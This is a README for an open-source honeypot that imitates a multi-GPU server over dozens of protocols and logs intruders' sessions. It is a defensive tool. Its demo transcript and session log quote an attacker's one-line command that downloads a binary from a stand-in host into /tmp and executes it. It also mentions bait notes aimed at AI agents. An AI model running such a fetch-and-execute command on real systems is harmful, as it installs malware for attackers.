# honeypot

A server that is not there. It poses as a machine with eight of the most sought-after GPUs money can buy, lets anybody in with the first password they try, and writes down what they do.

It is one Go program with no dependencies on the host. It speaks SSH, Telnet, HTTP, DNS and several dozen other protocols, from Ollama, Jupyter and the Kubernetes API to Redis, RDP and SIP. Behind them is one pretend machine, whose shell, files, processes and hardware agree with each other wherever you look. All of it is made up as it goes along, in memory: no attacker's command ever runs, and nothing is ever passed on.

```console
$ ssh root@203.0.113.10
root@203.0.113.10's password:
Welcome to NVIDIA DGX Server Version 7.6.0 (GNU/Linux 6.8.0-138-generic x86_64)
...
root@dgx-fra1-26:~# uptime
 23:52:52 up 67 days,  5:53,  1 user,  load average: 12.29, 12.73, 12.63
root@dgx-fra1-26:~# nvidia-smi
Wed Dec 23 23:52:53 2026
+-----------------------------------------------------------------------------------------+
| NVIDIA-SMI 580.178.04             Driver Version: 580.178.04     CUDA Version: 13.0     |
+-----------------------------------------+------------------------+----------------------+
| GPU  Name                 Persistence-M | Bus-Id          Disp.A | Volatile Uncorr. ECC |
| Fan  Temp   Perf          Pwr:Usage/Cap |           Memory-Usage | GPU-Util  Compute M. |
|                                         |                        |               MIG M. |
|=========================================+========================+======================|
|   0  NVIDIA B300 SXM6 AC            On  |   00000000:1A:00.0 Off |                    0 |
| N/A   60C    P0            996W / 1100W |  248335MiB / 275040MiB |     93%      Default |
|                                         |                        |             Disabled |
+-----------------------------------------+------------------------+----------------------+
...
root@dgx-fra1-26:~# cd /tmp && wget http://198.51.100.40/bins/x86_64 -O .x; chmod 777 .x; ./.x
--2026-12-23 23:52:54--  http://198.51.100.40/bins/x86_64
Connecting to 198.51.100.40:80... failed: No route to host.
```

And on the other side:

```console
$ sudo honeypot sessions 96da8b409e7c3fe8
12-23 23:52:51  198.51.100.7     ssh        conn.open      to port 22
12-23 23:52:51  198.51.100.7     ssh        login          root / hunter2  accepted
12-23 23:52:52  198.51.100.7     ssh        command        uptime
12-23 23:52:53  198.51.100.7     ssh        command        nvidia-smi
12-23 23:52:54  198.51.100.7     ssh        command        cd /tmp && wget hxxp://198.51.100.40/bins/x86_64 -O .x; chmod 777 .x; ./.x
12-23 23:52:57  198.51.100.7     ssh        file.download  root  hxxp://198.51.100.40/bins/x86_64  .x
```

## Quick start

To look round on your own machine, with nothing open to anybody else (this needs Go):

```sh
git clone https://github.com/The-IT-Dept/honeypot && cd honeypot
make run
ssh -p 2222 root@127.0.0.1      # in another window, with any password; it is the right one from then on
```

The dashboard is at <http://127.0.0.1:8099>.

For the internet, take **a separate machine with nothing else on it**, and read [docs/install.md](docs/install.md) first: your own SSH has to move out of the way before port 22 is taken.

With Docker:

```sh
docker run -d --name honeypot --restart unless-stopped --read-only --cap-drop ALL --security-opt no-new-privileges --memory 1600m \
  -v honeypot-state:/var/lib/honeypot \
  -p 22:22 -p 80:80 -p 443:443 -p 8000:8000 -p 8888:8888 -p 11434:11434 \
  ghcr.io/the-it-dept/honeypot:latest
docker exec honeypot /honeypot report
```

That runs the example configuration, which knows no `public_ip` and shows the dashboard to nobody. [Give it a file of your own](docs/install.md#docker) for both.

With a binary from the [releases](https://github.com/The-IT-Dept/honeypot/releases) and systemd:

```sh
sudo install -m 0755 honeypot /usr/local/bin/ && sudo mkdir -p /etc/honeypot
sudo honeypot init /etc/honeypot/honeypot.yaml      # then set public_ip and choose services
sudo honeypot check -config /etc/honeypot/honeypot.yaml
sudo install -m 0644 honeypot.service /etc/systemd/system/ && sudo systemctl enable --now honeypot
```

## What it pretends to be

| | Services |
| --- | --- |
| Getting in | SSH with SCP and SFTP, Telnet, ADB |
| Web and names | HTTP, HTTPS, authoritative DNS for domains of your own, and a fitting product behind each name in them: GitLab, webmail, a VPN |
| Models and tools | Ollama, vLLM, LiteLLM, Triton, Open WebUI, Jupyter, Ray, ComfyUI, Stable Diffusion web UI, Gradio, Langflow, MLflow, n8n, Qdrant, Chroma, MCP, DCGM exporter |
| Clusters | Docker, a registry, the Kubernetes API, kubelet, etcd, Consul, Nomad, Vault, MinIO, Portainer, Jenkins, Argo CD, Elasticsearch, Kibana, Prometheus, Grafana |
| Databases and files | Redis, MySQL, PostgreSQL, MongoDB, Memcached, ClickHouse, CouchDB, LDAP, ZooKeeper, rsync, FTP, TFTP |
| Windows | SMB, RDP, WinRM, SQL Server, VNC |
| The rest | SMTP, POP3, IMAP, SOCKS and HTTP proxies, SIP, RTSP, MQTT, Modbus, S7, SNMP, IPMI, SSDP, WinBox, BGP, X11, IRC, Minecraft, Finger, Gopher, WHOIS, and one that takes whatever comes |

[docs/services.md](docs/services.md) has the names, ports and options.

## How it stays safe

- **No attacker's input reaches the host.** The shell is an interpreter inside the program, its files are in memory, and its commands are Go functions. The source has no way to start another program, and a test reads the source to make sure: `os/exec`, `unsafe` and plugins are forbidden everywhere, and real files and outgoing connections in all but a few named packages, none of which speaks a protocol.
- **Nobody else is attacked through it.** Mail is accepted and kept. Tunnels, proxies and callbacks are recorded and refused, or answered by a pretence. A datagram never gets an answer longer than itself, except from DNS, which gives a stranger at most twice the length of the question and is limited for each source.
- **The one exception is off by default.** `fetch` lets the pretend `wget` download a file so that you can study it: one GET, to a public address, a few times an hour, and with no query but a random token.
- **Everything has a limit:** connections, memory, time, output, files, logs. Disk use has a ceiling, and writing stops before the disk is full.
- **Attacker text is handled as hostile** to you as well, in the terminal and in the dashboard.
- **Each install is a different machine.** Names, serial numbers, keys and bait come from a secret seed.

What it is not:

- **It is not undetectable.** It emulates; it does not run the real thing. The source is public, and somebody who sits down to tell it from a real server will manage. It is made for bots, and for people in a hurry. A machine that is a GPU server, a telephone exchange and a Minecraft server at once gives itself away, so by default it opens five to nine ports that one careless owner might, and not the same ones on every install.
- **It is not a sandbox.** Malware is kept, not run, so you see what it is and not what it would have done next.
- **It is not proof against its own bugs.** That is why it goes on a machine where a break-in would gain nothing. [SECURITY.md](SECURITY.md) says how to report one.

## What you get

Events as JSON Lines, terminal recordings, and the files attackers leave, all under size limits; a dashboard on loopback, with Prometheus metrics, which begins with the story of the last day: who got in, how, and what they did and left; a message to a webhook when it matters, if you want one; and `honeypot report`, `sessions`, `replay` and `tail` for the command line. Both search everything that was kept, by address, command, path, prompt, password or hash.

Both also say what is worth your time: what this sensor has never seen before, which sessions belong to one campaign by the keys, files, addresses and wallets they share, what each visitor was after over all the services it went through, and whether a script, a person or an AI agent was there, with the reasons. Agents are also [asked who they are](docs/services.md#notes-for-automated-assistants), in notes that only something which reads would follow, and some answer. `honeypot export` writes a block list, STIX or Suricata rules, and with `-public` a list that you can hand to anybody. [docs/logs.md](docs/logs.md) describes all of it.

## Configuration

`honeypot init` writes [an example with every field explained](deploy/honeypot.example.yaml), with a few of the listeners of a GPU server turned on, others for every seed. `-profile` takes [groups of them](docs/install.md#which-ports), such as `windows`, `databases` or `industrial`, and `-profile everything` is for collectors. `profile: gpu-node` in the file, or `gpu-node-wide`, is one believable machine with its management controller, and needs no list. The fields to look at are `public_ip`, `listeners`, `zones` if you have a domain for it, and `admin`.

## The law, and other people's data

You are responsible for running this lawfully where you are. This is not legal advice.

- Run it only on machines and networks you own, or have written permission to monitor. It records what is sent to it and nothing else on the network; keep it that way.
- What it records can be about real people: IP addresses, passwords that belong to somebody whose account was stolen, files taken from somebody else. Treat all of it as personal information. Keep it no longer than you need, limit who can see it, and take passwords and addresses out of what you publish.
- In Australia, the Telecommunications (Interception and Access) Act 1979 is about communications on their way to somebody else, so recording what reaches your own server is on firmer ground than listening to a network. The Privacy Act 1988 may apply to what you keep, depending on who you are. Get advice if you run this for an organisation.
- Do not hack back. If somebody uploads material that is a crime to possess, stop, do not copy it, and call the police or, in Australia, the ACCCE.

## Contributing

[CONTRIBUTING.md](CONTRIBUTING.md) has seven rules that are not negotiable, and the layout of the source.

## Licence

Apache 2.0. See [LICENSE](LICENSE). Some data comes from the products that are posed as, for their looks to be right, and keeps its own licence: the Python library ([list](internal/cmds/core/py/lib/LICENCES.txt)), Open WebUI's icons (its licence is in the archive with them), WordPress's list of REST routes (GPL-2.0-or-later), the English words of BIP-39 (MIT), and Bitcoin Core's list of calls (MIT). Their names and marks belong to their owners, who have nothing to do with this.
